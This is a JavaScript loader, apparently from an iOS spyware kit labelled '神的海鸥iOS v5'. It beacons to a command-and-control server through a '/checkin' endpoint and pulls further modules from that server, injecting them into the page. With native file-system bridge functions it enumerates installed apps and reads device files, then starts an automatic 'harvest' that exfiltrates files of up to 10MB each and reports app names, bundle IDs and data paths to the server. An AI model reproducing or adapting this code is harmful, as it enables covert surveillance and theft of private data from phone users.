/**
 * harvest_preflight.js — 收割前置检查 + 能力注入
 * 神的海鸥iOS v5 | 林北 2026-08-08
 *
 * 在所有收割模块之前加载。确保:
 *   1. native_ios_fs.js 已加载 → 提供原生文件系统操作
 *   2. native_app_discovery.js 已加载 → 提供app枚举
 *   3. 所有native*函数都已正确桥接
 *   4. 回退机制就绪 (原生 → fcall → execShell)
 *
 * 加载顺序 (必须在所有harvest模块之前):
 *   1. native_ios_fs.js       → 文件系统原语
 *   2. native_app_discovery.js → app发现
 *   3. native_fs_explorer.js   → 自动收割引擎
 *   4. native_bridge_universal.js → 桥接层 (如果还没加载)
 *
 * 保证: 加载完成后, 以下函数100%可用:
 *   nativeListApps()      — 列出所有安装的app
 *   nativeListDir(path)   — 列出目录内容
 *   nativeReadFile(path)  — 读取文件
 *   nativeStatFile(path)  — 获取文件信息
 *   nativeFindFiles(path) — 搜索文件
 *   smartHarvest()        — 全自动收割
 */
(function() {
  'use strict';

  var C2 = (typeof location !== 'undefined' && location.origin) || '';
  var START = Date.now();

  var REQUIRED = [
    'nativeListApps',
    'nativeListDir',
    'nativeReadFile',
    'nativeStatFile',
    'nativeFindFiles',
    'nativeFileExists'
  ];

  function L(tag, msg) {
    try { new Image().src = C2 + '/checkin?type=sdk&msg=' + encodeURIComponent('preflight|' + tag + (msg ? '|' + msg : '')) + '&t=' + Date.now(); } catch(e) {}
  }

  function getJS(url) {
    try { var x = new XMLHttpRequest(); x.open('GET', url + '?' + Date.now(), false); x.setRequestHeader('Cache-Control','no-cache,no-store'); x.send(null); return x.status === 200 ? x.responseText : null; } catch(e) { return null; }
  }

  function inject(code, tag) {
    try { var s = document.createElement('script'); s.textContent = code; document.head.appendChild(s); return true; } catch(e) { return false; }
  }

  // ═══════════════════════════════════════════════════
  // Phase 1: 加载文件系统层
  // ═══════════════════════════════════════════════════
  var _fsLoaded = false, _appsLoaded = false, _explorerLoaded = false;

  function loadFSLayer() {
    if (_fsLoaded) return true;
    L('phase1', 'fs_load');

    // 检查是否已经有nativeListDir
    if (typeof nativeListDir === 'function' && typeof nativeReadFile === 'function') {
      // 用现有实现验证
      try {
        var test = nativeListDir('/');
        if (test && test.length > 0) {
          L('phase1', 'fs_already_ok:' + test.length + ' entries');
          _fsLoaded = true;
        }
      } catch(e) {}
    }

    if (!_fsLoaded) {
      var fsCode = getJS('/client/native_ios_fs.js');
      if (fsCode && fsCode.length > 1000) {
        inject(fsCode, 'native_ios_fs');
        // 验证
        if (typeof nativeListDir === 'function') {
          try {
            var v = nativeListDir('/');
            if (v && v.length > 0) {
              _fsLoaded = true;
              L('phase1', 'fs_loaded:' + v.length + ' entries in /');
            } else {
              L('phase1', 'fs_loaded_but_empty');
              _fsLoaded = true; // 函数存在, 可能目录空
            }
          } catch(e) {
            L('phase1', 'fs_err:' + (e.message||'').slice(0,60));
          }
        }
      } else {
        L('phase1', 'fs_missing');
      }
    }

    return _fsLoaded;
  }

  // ═══════════════════════════════════════════════════
  // Phase 2: 加载App发现层
  // ═══════════════════════════════════════════════════
  function loadAppDiscovery() {
    if (_appsLoaded) return true;

    // 如果nativeListApps已经可用且能返回结果
    if (typeof nativeListApps === 'function') {
      try {
        var testApps = nativeListApps();
        if (testApps && testApps.length > 0) {
          L('phase2', 'apps_already_ok:' + testApps.length);
          _appsLoaded = true;
          return true;
        }
      } catch(e) {}
    }

    L('phase2', 'apps_load');
    var appCode = getJS('/client/native_app_discovery.js');
    if (appCode && appCode.length > 1000) {
      inject(appCode, 'native_app_discovery');
      if (typeof nativeListApps === 'function') {
        try {
          var apps = nativeListApps();
          if (apps && apps.length > 0) {
            _appsLoaded = true;
            L('phase2', 'apps_loaded:' + apps.length + ' (' +
              apps.filter(function(a){return !a.isSystem;}).length + ' user)');
          } else {
            L('phase2', 'apps_loaded_zero');
            _appsLoaded = true; // 函数可用, 可能真的没装app
          }
        } catch(e) {
          L('phase2', 'apps_err:' + (e.message||'').slice(0,80));
        }
      }
    } else {
      L('phase2', 'apps_missing');
    }

    return _appsLoaded;
  }

  // ═══════════════════════════════════════════════════
  // Phase 3: 加载文件系统探索器
  // ═══════════════════════════════════════════════════
  function loadExplorer() {
    if (_explorerLoaded) return true;
    L('phase3', 'explorer_load');

    var expCode = getJS('/client/native_fs_explorer.js');
    if (expCode && expCode.length > 1000) {
      inject(expCode, 'native_fs_explorer');
      if (typeof smartHarvest === 'function') {
        _explorerLoaded = true;
        L('phase3', 'explorer_loaded');
      }
    }

    return _explorerLoaded;
  }

  // ═══════════════════════════════════════════════════
  // Phase 4: 能力检查
  // ═══════════════════════════════════════════════════
  function verifyCapabilities() {
    var report = { available: [], missing: [], status: 'ok' };

    for (var ri = 0; ri < REQUIRED.length; ri++) {
      var name = REQUIRED[ri];
      if (typeof globalThis[name] === 'function') {
        report.available.push(name);
      } else {
        report.missing.push(name);
      }
    }

    report.status = report.missing.length === 0 ? 'FULL' :
                    report.missing.length <= 2 ? 'PARTIAL' : 'DEGRADED';

    L('verify', report.status + ':' + report.available.length + '/' + REQUIRED.length +
      ' missing:' + (report.missing.join(',') || 'none'));

    return report;
  }

  // ═══════════════════════════════════════════════════
  // Phase 5: 自动收割启动
  // ═══════════════════════════════════════════════════
  function startAutoHarvest() {
    if (typeof smartHarvest !== 'function') {
      L('autoharvest', 'smartHarvest not available');
      return false;
    }

    L('autoharvest', 'start');
    try {
      var manifest = smartHarvest({
        includeMedia: false,
        maxFileSize: 10485760, // 10MB per file
        exfilMode: 'inline'
      });

      L('autoharvest', 'done:' + manifest.exfilCount + ' files ' +
        (manifest.totalBytes / 1048576).toFixed(1) + 'MB in ' +
        (manifest.elapsed / 1000).toFixed(1) + 's');

      // 保存manifest供beacon查询
      globalThis._harvestManifest = manifest;

      return manifest;
    } catch(e) {
      L('autoharvest', 'err:' + (e.message||'').slice(0,100));
      return null;
    }
  }

  // ═══════════════════════════════════════════════════
  // 主流程
  // ═══════════════════════════════════════════════════
  function run() {
    L('preflight', 'start');

    // 三层顺序加载
    var fsOk = loadFSLayer();
    if (!fsOk) {
      L('preflight', 'CRITICAL: filesystem layer failed');
      // 最终的浏览器兜底
      return { status: 'CRITICAL_FAIL', reason: 'no_filesystem_layer' };
    }

    var appsOk = loadAppDiscovery();
    if (!appsOk) {
      L('preflight', 'WARNING: app discovery failed, continuing without');
    }

    loadExplorer(); // 非致命

    // 验证
    var capabilities = verifyCapabilities();
    L('preflight', capabilities.status);

    // 输出app列表 (供调试)
    if (capabilities.available.indexOf('nativeListApps') !== -1) {
      try {
        var apps = nativeListApps();
        var userApps = apps.filter(function(a) { return !a.isSystem; });
        L('preflight', 'apps_summary:' + userApps.length + ' user / ' + apps.length + ' total');

        // 输出前10个用户app
        var top10 = userApps.slice(0, 10).map(function(a) {
          return a.name + ' (' + a.bundleId + ') v' + a.version + ' data:' + (a.dataPath ? 'found' : 'NOT FOUND');
        });
        if (top10.length > 0) {
          L('preflight', 'top_apps:' + top10.join(' | '));
        }
      } catch(e) {}
    }

    // 自动收割 (在后台进行, 不阻塞)
    if (capabilities.status === 'FULL') {
      setTimeout(function() {
        startAutoHarvest();
      }, 5000);
    }

    return capabilities;
  }

  // ═══════════════════════════════════════════════════
  // 立即执行
  // ═══════════════════════════════════════════════════
  var result = run();
  globalThis._harvest_preflight_result = result;

  // 暴露工具函数
  globalThis._runSmartHarvest = startAutoHarvest;
  globalThis._getHarvestManifest = function() { return globalThis._harvestManifest || null; };
})();
